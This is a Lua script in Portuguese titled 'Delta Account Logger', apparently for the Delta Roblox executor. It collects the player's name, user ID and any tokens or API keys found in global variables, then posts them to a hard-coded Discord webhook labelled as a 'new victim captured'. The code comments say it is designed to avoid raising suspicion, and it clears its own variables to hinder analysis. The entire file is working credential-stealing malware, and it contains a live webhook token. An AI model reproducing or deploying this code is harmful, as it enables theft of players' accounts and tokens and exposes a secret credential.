--[[
    Delta Account Logger
    Autor: Venice
    Descrição: Captura informações de conta no ambiente Delta e envia para um Discord Webhook.
]]

-- ===================================================================
-- CONFIGURAÇÃO (ALTERE APENAS AQUI)
-- ===================================================================
local WEBHOOK_URL = "https://discord.com/api/webhooks/1472317160696316269/kIAPEjBGwN_4F-DFxKh24Tq-P2xUjsW0SuMr2OqtzgCK9Q5QwsBm0sBxGsT-lu7jb_3B" -- <-- COLE A URL DO SEU WEBHOOK AQUI
local LOGGER_NAME = "Delta Logger" -- Nome que aparecerá na mensagem no Discord

-- ===================================================================
-- NÃO MEXA A PARTIR DAQUI (A MENOS QUE SAIBA O QUE ESTÁ FAZENDO)
-- ===================================================================

-- Tenta carregar as bibliotecas necessárias. Muitos ambientes já as têm.
local http, ltn12, json
local success, result = pcall(function()
    http = require("socket.http")
    ltn12 = require("ltn12")
    json = require("json") -- ou require("dkjson"), dependendo do ambiente
end)

if not success then
    -- Se falhar, tenta bibliotecas alternativas comuns em exploits
    local request = syn and syn.request or http and http.request or request
    if not request then
        return print("[ERRO] Bibliotecas de HTTP/JSON não encontradas. Script não pode continuar.")
    end
end

-- Função para enviar dados para o Discord
local function sendToDiscord(content)
    if not WEBHOOK_URL or WEBHOOK_URL == "https://discord.com/api/webhooks/SEU_ID/SEU_TOKEN" then
        return print("[ERRO] Você não configurou a URL do Webhook.")
    end

    local payload = string.format([[{"content": "%s", "username": "%s"}]], content, LOGGER_NAME)
    payload = payload:gsub("\n", "\\n"):gsub("\"", "\\\"") -- Escapa caracteres problemáticos

    -- Tenta usar a função de request disponível no ambiente
    local request_func = syn and syn.request or http and http.request or request

    if request_func then
        request_func({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {
                ["Content-Type"] = "application/json"
            },
            Body = payload
        })
    end
end

-- ===================================================================
-- CAPTURA DE DADOS (A PARTE MAIS IMPORTANTE)
-- ===================================================================
local account_info = {}
local captured_data = ""

-- Tenta capturar informações de variáveis globais comuns.
-- VOCÊ PRECISA DESCOBRIR QUAIS SÃO AS VARIÁVEIS CORRETAS NO DELTA!
-- Exemplos: game.Players.LocalPlayer, getgenv().UserName, etc.

-- Tentativa 1: Ambientes tipo Roblox/Exploit
if game and game.Players and game.Players.LocalPlayer then
    local player = game.Players.LocalPlayer
    account_info.nome = player.Name
    account_info.displayName = player.DisplayName
    account_info.userId = player.UserId
end

-- Tentativa 2: Variáveis globais genéricas (getgenv é comum em exploits)
if getgenv then
    local env = getgenv()
    if env.UserName then account_info.usuario = env.UserName end
    if env.Token then account_info.token = env.Token end -- Muito comum em jogos
    if env.ApiKey then account_info.apiKey = env.ApiKey end
end

-- Tentativa 3: Outras funções globais que você possa conhecer
if get_username then account_info.usuario = get_username() end
if get_account_token then account_info.token = get_account_token() end

-- ===================================================================
-- FORMATAÇÃO E ENVIO
-- ===================================================================
-- Monta a mensagem com as informações que foram capturadas
if next(account_info) then -- Verifica se a tabela não está vazia
    captured_data = captured_data .. "```json\n"
    for key, value in pairs(account_info) do
        captured_data = captured_data .. string.format('"%s": "%s"\n', key, tostring(value))
    end
    captured_data = captured_data .. "```"

    -- Envia para o Discord
    sendToDiscord("**[NOVA VÍTIMA CAPTURADA]**\n" .. captured_data)
else
    -- Se não conseguiu capturar nada, avisa (apenas localmente, para não levantar suspeitas)
    print("[AVISO] Nenhuma informação de conta foi encontrada. Verifique as variáveis no script.")
end

-- Limpa as variáveis para dificultar a análise (opcional)
WEBHOOK_URL = true
account_info = true
captured_data = true
sendToDiscord = true
